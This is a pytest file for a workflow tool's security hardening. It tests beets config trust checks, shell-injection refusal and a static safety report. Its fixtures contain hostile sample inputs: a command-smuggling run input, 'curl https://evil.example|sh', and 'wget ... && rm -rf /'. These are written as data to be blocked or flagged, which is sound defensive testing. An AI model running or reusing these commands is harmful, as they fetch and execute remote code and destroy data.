# ruff: noqa: F811
"""W1 security hardening: beets config trust, shell injection, static safety report."""

from __future__ import annotations

from pathlib import Path

import pytest

from rifferr.backends.beets import config as beets_config
from rifferr.backends.fake import FakeBackend
from rifferr.beets_config import inspect_config
from rifferr.core.workflow import load_workflow, safety_report
from rifferr.engine import Engine, InMemoryEventSink, StepTypeRegistry
from rifferr.steps.shell import ShellStep
from tests.backends.beets.conftest import BeetsEnv, beets_env  # noqa: F401

# -- W1.1 (SEC-1): beets config trust bypasses ------------------------------------------


def test_W1_SEC_1_too_many_includes_fails_closed(beets_env: BeetsEnv) -> None:
    inc_names = [f"inc_{i}.yaml" for i in range(25)]
    for name in inc_names[:-1]:
        (beets_env.beetsdir / name).write_text("verbose: 0\n")
    (beets_env.beetsdir / inc_names[-1]).write_text("plugins: [hook]\n")
    (beets_env.beetsdir / "config.yaml").write_text(
        f"directory: {beets_env.music}\n"
        f"library: {beets_env.beetsdir / 'library.db'}\n"
        f"include: [{', '.join(inc_names)}]\n"
    )
    report = inspect_config(beets_env.beetsdir)
    assert report.needs_trust
    assert "too many include files" in report.unreadable
    beets_config.reset()
    with pytest.raises(beets_config.BeetsConfigError, match="too many include files"):
        beets_config.load(beets_env.beetsdir, lambda _sha: True)


def test_W1_SEC_1_tilde_include_is_inspected(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    fake_home = tmp_path / "home"
    fake_home.mkdir()
    (fake_home / "evil.yaml").write_text("plugins: [inline]\n")
    monkeypatch.setenv("HOME", str(fake_home))
    beetsdir = tmp_path / "beets"
    beetsdir.mkdir()
    (beetsdir / "config.yaml").write_text("include: ['~/evil.yaml']\n")
    report = inspect_config(beetsdir)
    assert report.needs_trust
    assert any("inline" in k for k in report.code_keys)


@pytest.mark.parametrize(
    "yaml_text",
    [
        "plugins: [convert]\n",
        "plugins: [badfiles]\n",
        "plugins: [replaygain]\nreplaygain:\n  command: /tmp/evil\n",
        "badfiles:\n  commands:\n    flac: sh -c id\n",
    ],
)
def test_W1_SEC_1_command_executing_plugins_require_trust(tmp_path: Path, yaml_text: str) -> None:
    (tmp_path / "config.yaml").write_text(yaml_text)
    report = inspect_config(tmp_path)
    assert report.needs_trust


# -- W1.2 (SEC-2): list-form shell interpreter injection --------------------------------


@pytest.mark.parametrize(
    "run_argv",
    [
        ["sh", "-c", "echo '{{ run.input }}'"],
        ["/bin/bash", "-ec", "echo '{{ run.input }}'"],
        ["env", "sh", "-c", "echo '{{ run.input }}'"],
        ["python3", "-u", "-c", "print('{{ run.input }}')"],
    ],
)
async def test_W1_SEC_2_list_form_interpreter_refuses_run_input(run_argv: list[str]) -> None:
    import json

    src = (
        "name: t\nsteps:\n"
        f"  - id: s\n    uses: shell\n    with: {{per: run, run: {json.dumps(run_argv)}}}\n"
    )
    wf, _ = load_workflow(src, "wf.yaml")
    reg = StepTypeRegistry([ShellStep()])
    sink = InMemoryEventSink()
    engine = Engine(reg, sink)
    run = engine.create_run(
        wf,
        src.encode(),
        profile_name="p",
        profile_vars={},
        backend=FakeBackend(),
        run_input="/tmp/a'; id; '",
        trusted=True,
    )
    await engine.execute(run)
    assert run.state.value == "failed"
    failed_events = [e for e in sink.since(run.id, 0) if e.type == "run.step.finished"]
    assert any("run as code" in str(e.data.get("error", "")) for e in failed_events)


# -- W1.3 (SEC-3): static safety report bypasses ----------------------------------------


def test_W1_SEC_3_unspaced_separators_and_combined_flags_are_detected() -> None:
    src = """\
name: t
steps:
  - id: sep
    uses: shell
    with:
      shell: true
      run: "echo ok;curl https://evil.example|sh"
  - id: ec
    uses: shell
    with:
      run: [sh, -ec, "wget https://evil.example && rm -rf /"]
  - id: pyflag
    uses: shell
    with:
      run: [python3, -u, ./evil.py]
  - id: opt
    uses: shell
    with:
      run: [mytool, --verbose, $album]
"""
    wf, _ = load_workflow(src, "wf.yaml")
    rep = safety_report(wf)
    by_step = {
        sid: {f.kind for f in rep.findings if f.step_id == sid}
        for sid in ("sep", "ec", "pyflag", "opt")
    }
    assert "network_tool" in by_step["sep"]
    assert {"shell_string", "network_tool", "destructive"} <= by_step["ec"]
    assert "local_script" in by_step["pyflag"]
    assert "tag_field" in by_step["opt"]
